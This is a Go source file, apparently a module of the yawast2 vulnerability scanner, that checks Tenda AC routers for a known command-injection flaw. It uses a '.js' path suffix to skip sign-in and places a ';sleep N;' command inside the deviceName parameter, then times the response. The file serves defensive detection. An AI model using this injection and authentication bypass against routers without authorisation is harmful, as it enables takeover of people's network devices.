package apps

import (
	"context"
	"net/http"
	"net/url"
	"regexp"
	"strconv"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Tenda{}) }

const ruleTendaUSB = "app.tenda.cve-2020-10987"

var tendaTitle = regexp.MustCompile(`(?i)<title>\s*Tenda`)

// Tenda checks Tenda's AC routers for CVE-2020-10987 (AC15 and others) and
// CVE-2018-14558 (AC7, AC9, AC10): /goform/setUsbUnload puts deviceName in
// a shell command, and a path ending in .js needs no sign-in. The probe
// ejects a drive that isn't there, and sleeps, timed. Validated on the AC15
// 15.03.05.19 in test/labs/firmware.
type Tenda struct{}

func (Tenda) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.tenda",
		Name: "Tenda router command injection (CVE-2020-10987, CVE-2018-14558)",
		Description: "On Tenda routers, puts a sleep in the name of a USB drive to eject, one that isn't there, timed: " +
			"the answer delayed as asked is the finding. Nothing but sleep runs.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "tenda", "device", "cmdi", "rce"},
		Rules:         []string{ruleTendaUSB},
	}
}

func (Tenda) Run(ctx context.Context, env *engine.Env) error {
	tenda := false
	for _, ex := range pages(env) {
		// Its pages, or the redirect to them (GoAhead's, by another name).
		tenda = tenda || tendaTitle.Match(ex.Body) ||
			(ex.Response.Header.Get("Server") == "Http Server" && strings.Contains(string(ex.Body), "This document has moved to a new"))
	}
	if !tenda {
		return nil
	}
	const page = "/goform/setUsbUnload/.js"
	drive := "yw" + strings.ToLower(inject.Letters(6))
	name := func(secs int) string { return drive + ";sleep " + strconv.Itoa(secs) + ";" }
	res, ex := sleptFor(ctx, env, func(ctx context.Context, secs int) (*http.Request, error) {
		return rawRequest(ctx, env, http.MethodGet, page+"?deviceName="+url.PathEscape(name(secs)), "")
	})
	if res == nil {
		return nil
	}
	emitSlept(env, ruleTendaUSB, "the name of the USB drive to eject", name(res.Seconds),
		finding.Location{URL: env.Target.ResolveReference(&url.URL{Path: page}).String(), Method: http.MethodGet,
			Parameter: "deviceName", ParameterIn: "query"}, res, ex, nil)
	return nil
}
